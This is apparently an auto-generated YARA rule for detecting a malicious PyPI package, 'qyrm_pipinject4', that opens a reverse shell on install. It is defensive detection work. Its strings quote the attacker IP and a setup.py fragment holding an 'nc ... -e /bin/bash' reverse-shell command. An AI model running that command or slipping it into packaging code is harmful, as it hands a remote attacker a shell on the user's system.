rule CMP198_PyPI_reverse_shell
{
    meta:
        description = "Sinh tu dong tu bao cao agent CMP198 (IOC va ma co bang chung)"
        author = "agent"
        date = "2026-12-31"
        hash = "9f9522b2d22b05711932c777df1221e51af19b0bd607c1776186610bcfed44ee"
        package = "qyrm_pipinject4==1.0"
        behavior = "reverse_shell"
    strings:
        $ioc0 = "43.142.15.10" ascii wide nocase
        $ioc0_b64 = "43.142.15.10" base64
        $near0 = "os.system(\"nc 43.142.15.10 5555 -e /bin/bash | /bin/bash -i >& /" ascii
        $near1 = "with open(\"README.md\", \"r\", encoding=\"utf-8\") as fh:" ascii
        $near2 = "long_description = fh.read()" ascii
        $near3 = "setuptools.setup(" ascii
        $near4 = "name='qyrm_pipinject4'," ascii
        $near5 = "version='1.0'," ascii
        $near6 = "author_email=''," ascii
        $near7 = "description=''," ascii
    condition:
        filesize < 2MB and (any of ($ioc*) or 6 of ($near*))
}
